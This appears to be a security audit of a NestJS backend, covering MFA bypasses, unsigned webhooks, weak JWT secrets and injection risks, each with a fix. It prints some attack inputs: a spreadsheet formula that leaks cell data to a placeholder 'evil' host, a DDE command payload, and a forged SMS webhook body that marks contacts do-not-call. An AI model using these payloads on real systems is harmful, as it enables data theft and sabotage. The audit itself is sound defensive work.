# Backend Findings (NestJS — `clariva_backend`)

Two lenses: **Authentication & Authorization (BA-xx)** and **Injection & Data Handling (BI-xx)**. Paths are under `clariva_backend/src/`.

---

# Part A — Authentication & Authorization

## BA-01 — MFA-pending temp token is a fully valid session token (MFA bypass) — **Critical**
- **Location:** `auth/jwt.strategy.ts:23-29`; token minted at `auth/auth.service.ts:86-89`
- **Description:** When MFA is required, the server issues a temp token signed with the **same JWT secret** as a normal session token (`this.jwt.sign({ sub: user.id, mfaPending: true }, { expiresIn: '5m' })`). `JwtStrategy.validate()` never inspects `mfaPending`, so the temp token authorizes every `@UseGuards(JwtAuthGuard)` route.
- **Exploit:** Attacker with the victim's password calls `POST /auth/login` → receives `{ mfaRequired: true, tempToken }`. Instead of completing MFA, sends `Authorization: Bearer <tempToken>` to `/auth/me`, `/:sector/contacts`, etc. — full MFA bypass within 5 minutes.
- **Fix:** In `JwtStrategy.validate`, reject tokens carrying `mfaPending`. Use a distinct secret/audience and a `purpose` claim for the MFA-temp token.

## BA-02 — Client self-elects `portal:'admin'` to bypass MFA — **Critical**
- **Location:** `auth/auth.service.ts:85`; `auth/dto/auth.dto.ts:10-13`
- **Description:** MFA enforcement is gated on a **client-supplied** field: `if (user.mfaEnabled && dto.portal !== 'admin')`. Any caller can set `"portal":"admin"` to skip the MFA branch and receive a full session token directly.
- **Exploit:** Attacker with a password POSTs `/auth/login` with `{"portal":"admin"}`; MFA branch is skipped; full token returned in the body, valid for all client data routes. (Actual `/admin/*` endpoints stay safe — `AdminGuard` re-checks DB `isAdmin` — but the session token is fully valid for client data.)
- **Fix:** Never let the request decide whether MFA applies. Derive the portal from a trusted source; enforce MFA whenever `user.mfaEnabled` is true.

## BA-03 — Admin accounts are exempt from MFA — **High**
- **Location:** `auth/auth.service.ts:84-91`
- **Description:** "Admin portal bypasses MFA" — admins (highest-value: account creation, password resets, manual credit top-ups) are the only accounts with no second factor.
- **Exploit:** A phished/reused admin password = immediate full admin access, no second factor.
- **Fix:** Enforce MFA most strictly for admins; remove the exemption.

## BA-04 — No JWT revocation on logout / password change / lock — **High**
- **Location:** `auth/auth.controller.ts:128-142` (logout only clears the cookie); `auth/auth.service.ts:293-347` (changePassword); lock at `:42-46`
- **Description:** Tokens are stateless, 1-day TTL, no denylist, no `tokenVersion`/`passwordChangedAt` claim. Logout, password change, admin reset, and lock do **not** invalidate previously issued tokens.
- **Exploit:** A stolen token keeps working for up to 24h even after the victim "logs out" or changes their password.
- **Fix:** Add a `tokenVersion`/`passwordChangedAt` claim checked in `JwtStrategy.validate`, bumped on logout/password-change/reset/lock; or short access token + revocable refresh token.

## BA-05 — Lockout enumeration, no auto-unlock (DoS), verbose messages — **High**
- **Location:** `auth/auth.service.ts:42-75`
- **Description:** Distinct error strings (`'Account is not active'`, `'Invalid credentials. N attempts remaining'`, `'Account is locked'`) enable **user enumeration** and reveal remaining attempts. Lockout is permanent (cleared only by an admin) → 5 bad logins **DoS** any known email indefinitely.
- **Fix:** Single generic failure message; time-based auto-unlock / exponential backoff; per-IP throttling.

## BA-06 — No rate limiting on auth endpoints — **High**
- **Location:** `app.module.ts:53-56` (Throttler defines only `api-general`/`api-create`); `auth/auth.controller.ts` (no `@Throttle`/guard)
- **Description:** No global `ThrottlerGuard`; throttling applies only to the public API controller. `/auth/login`, `/auth/mfa/verify`, `/auth/change-password` are unthrottled. MFA verify (`auth.service.ts:248`) has **no attempt limit** on the 6-digit TOTP.
- **Exploit:** Brute-force the 6-digit MFA code (renewable 5-min temp token, `window:1`); credential-stuff login across accounts (lockout is per-account, not per-IP).
- **Fix:** Strict IP throttle on all `/auth/*`; dedicated attempt counter + lock on MFA verification.

## BA-07 — `updateProfile` accepts an unvalidated `any` body — **Medium**
- **Location:** `auth/auth.controller.ts:122-126`; `auth/auth.service.ts:377-395`
- **Description:** `@Patch('profile') @Body() dto: any` — with no DTO class the global `ValidationPipe({whitelist:true})` does no stripping; invites mass-assignment if the service spread is ever widened.
- **Fix:** Introduce `UpdateProfileDto` with `@IsOptional()/@IsString()` fields.

## BA-08 — CORS reflects multiple origins with `credentials:true` + dev fallback — **Medium**
- **Location:** `main.ts:44-51`
- **Description:** Falls back to `['http://localhost:3001','http://localhost:3002']` if `CORS_ORIGIN` is unset; combined with credentialed cookies, a misconfig allows credentialed cross-site requests. No guard that `CORS_ORIGIN` is set in prod.
- **Fix:** Fail closed in production if `CORS_ORIGIN` is unset; never fall back to localhost in prod.

## BA-09 — Structured/guessable JWT secret; same secret for admin + client — **Medium**
- **Location:** `.env` `JWT_SECRET`; `auth/auth.module.ts:19`; `auth/jwt.strategy.ts:19`
- **Description:** `JWT_SECRET="clariva-ai-jwt-secret-2026-!@#$%^&*-..."` is human-readable/structured, far weaker than its length implies, and signs admin + client + MFA-temp tokens. (`JwtModule` correctly uses `getOrThrow` — no insecure fallback.) See also INF-08.
- **Fix:** Replace with a cryptographically random 256-bit secret (`openssl rand -base64 48`); separate secrets/audiences per token type; rotate.

## BA-10 — Stripe webhook swallows handler errors after 200 — **Medium (integrity)**
- **Location:** `payments/stripe/stripe-webhook.controller.ts:75-83`
- **Description:** Signature verification is correct, but any handler error is caught and 200 is still returned, so failed credit top-ups are silently dropped (Stripe won't retry).
- **Fix:** Return non-2xx on handler failure so Stripe retries; persist a dead-letter record.

## BA-11 — Spoofable IP/User-Agent in audit logs — **Low**
- **Location:** `auth/auth.controller.ts:28` (`req.headers['x-forwarded-for']`); `campaigns.controller.ts:67`; `sms-campaigns.controller.ts:61`
- **Description:** Client-supplied `X-Forwarded-For` is trusted for the security audit trail (login history, campaign launch records) with no trusted-proxy config.
- **Fix:** `app.set('trust proxy', <n>)` and read `req.ip`.

## BA-12 — Consent-campaigns controller bypasses validated sector — **Low (correctness)**
- **Location:** `consent-campaigns/consent-campaigns.controller.ts:38,50,63,77`
- **Description:** Uses `sector.toUpperCase()` from the raw param instead of `req.sector` (yields `REAL-ESTATE` instead of `REAL_ESTATE`). Authorization is **not** weakened (`SectorGuard` validates first), but it's inconsistent.
- **Fix:** Use `req.sector` like the other controllers.

---

# Part B — Injection & Data Handling

## BI-01 — Telnyx SMS webhook has NO signature verification — **Critical**
- **Location:** `telnyx/telnyx.controller.ts:10-30`; processed in `telnyx/telnyx.service.ts:42-213`
- **Description:** Accepts unauthenticated `@Body() body: any` with no Telnyx Ed25519 signature/timestamp check. `processInbound` resolves the contact purely by attacker-supplied `fromPhone` (`accountContact.findFirst({ where: { phone } })`) and mutates consent state, marks contacts DNC, writes `smsResponse` rows, records sentiment.
- **Exploit:** POST `{"data":{"event_type":"message.received","payload":{"from":{"phone_number":"+1555…"},"text":"STOP"}}}` → any victim contact set to `DNC` and campaign contacts to `BLOCKED_DNC` (sabotage a competitor). `"YES"`/numeric replies forge consent / poison ML/intelligence data.
- **Fix:** Verify the Telnyx `Telnyx-Signature-Ed25519` + `Telnyx-Timestamp` against the raw body (capture raw body as done for Stripe in `main.ts`); reject unsigned/invalid; add a freshness window.

## BI-02 — RVM (Slybroadcast) webhook is unauthenticated, trusts query-param IDs — **High**
- **Location:** `campaigns/rvm-webhook.controller.ts:21-67`
- **Description:** `POST /campaigns/rvm-webhook?campaignId=…&contactId=…` has no guard/secret. Trusts `campaignId`/`contactId` from the query string + a free-form pipe-delimited body, then calls `handleRvmWebhook(...)`.
- **Exploit:** Guess/enumerate IDs → POST crafted dispositions to forge per-contact call outcomes, corrupting reporting and billing/refund logic.
- **Fix:** Add a per-campaign HMAC/secret token to the `c_dispo_url` (generated in `slybroadcast.service.ts:71`) and validate it; verify `sessionId` matches stored `rvmStatus` before applying.

## BI-03 — Global ValidationPipe missing `forbidNonWhitelisted` + `any` bodies — **Medium**
- **Location:** `main.ts:41`; `telnyx/telnyx.controller.ts:12`; `campaigns/rvm-webhook.controller.ts:26`; stripe webhook event objects
- **Description:** `whitelist:true` strips unknown props but doesn't reject them; several handlers type the body as `any`, bypassing DTO validation entirely.
- **Fix:** Set `forbidNonWhitelisted: true`; replace `@Body() body: any` with validated DTOs (especially on webhook controllers once signatures are enforced).

## BI-04 — S3 object-key built from unsanitized uploaded filename extension — **Medium**
- **Location:** `voices/voices.service.ts:106-109`
- **Description:** `const ext = file.originalname.split('.').pop() || 'wav'` is interpolated directly into the S3 `Key` with no allow-list (mimetype is allow-listed at `:96`, but the extension used for the key is not). Filenames with `/`, `..`, or `%00` can inject into the key path.
- **Fix:** Map the validated `mimetype` to a fixed extension allow-list (e.g. `audio/wav → wav`) or strip to `[a-z0-9]{1,5}`.

## BI-05 — CSV/Excel export formula injection — **Medium**
- **Location:** `contacts/contacts.service.ts:370-407` (used by `/:sector/contacts/download`, `contacts.controller.ts:124-136`)
- **Description:** `generateCsv` only quotes values containing a comma; no formula-injection neutralization. Exported `first_name`/`last_name`/`county` come from user-uploaded contact files stored verbatim.
- **Exploit:** A contact named `=HYPERLINK("http://evil/?"&A1,"click")` or `=cmd|'/c calc'!A1` executes when an operator opens the exported CSV/XLSX in Excel/Sheets (stored → export injection).
- **Fix:** Prefix any cell beginning with `= + - @`, tab, or CR with a single quote; fix CSV quoting to escape embedded `"`, newlines, `\r`.

## BI-06 — Vulnerable `xlsx@0.18.5` parses untrusted uploads + no upload size limits — **Medium**
- **Location:** `package.json:60`; `campaigns/contacts-parser.service.ts:24`; `contacts.service.ts`
- **Description:** `XLSX.read(file.buffer)` parses attacker-controlled bytes with the npm-published `xlsx@0.18.5` (prototype pollution CVE-2023-30533 + ReDoS; no fix on npm). `FileInterceptor` sets no `limits`, so the whole file is buffered in RAM; the 1M-row cap (`contacts-parser.service.ts:33`) is checked only **after** parsing.
- **Fix:** Migrate to the patched SheetJS distribution or an alternative; add `limits: { fileSize, files: 1 }` to every `FileInterceptor`; reject by byte size before parsing.

## BI-07 — SSRF surface (currently mitigated) — **Low / Info**
- **Location:** `intelligence/intelligence.service.ts:166-201`; `slybroadcast.service.ts:84`; `telnyx.service.ts:26`
- **Description:** Outbound `fetch` hosts come from server env vars keyed by the `Sector` enum; `endpoint` is allow-listed; `date_range` is a fixed integer set. Audio URLs are server-generated S3 presigned URLs. **No user-controlled host/path today.** Risk is regression.
- **Fix:** Keep the allow-list; if URL-ish input is ever accepted, validate against a host allow-list and block private/link-local ranges.

## BI-08 — Static serving / download routes — no traversal found — **Info**
- **Location:** `main.ts:31-36`
- **Description:** `/download/sample-csv` serves a hardcoded path; `useStaticAssets(public)` has no user-controlled concatenation; `/:sector/contacts/download` returns generated buffers. No path traversal.

## BI-09 — Prisma usage — SQL injection clean — **Info**
- **Location:** `payments/payments.service.ts:41-56`
- **Description:** The only raw SQL is a tagged-template `$queryRaw` (parameterized — not injectable). No `$queryRawUnsafe`/`$executeRawUnsafe` or string-concatenated SQL anywhere. **No SQL injection.**

## Positive controls (verified good)
- Tenant isolation in `campaigns.service`/`contacts.service`/`voices.service` consistently scopes by `accountId` (+ sector) — **no IDOR** on the `:sector/:id` client routes.
- Admin routes use `@UseGuards(JwtAuthGuard, AdminGuard)`; `AdminGuard` re-checks the **DB** `isAdmin` flag (`admin.guard.ts:14-18`).
- Public API key auth (`api/api-key.guard.ts`): indexed `keyId` lookup + bcrypt compare, generic 401s, sector + live-entitlement re-check, audit logging, per-key rate limiting, required `Idempotency-Key`. Keys stored as bcrypt hashes, shown once.
- Stripe webhook signature verified before processing. bcrypt (cost 10) for passwords + API keys. `crypto.randomUUID()` IDs (not predictable).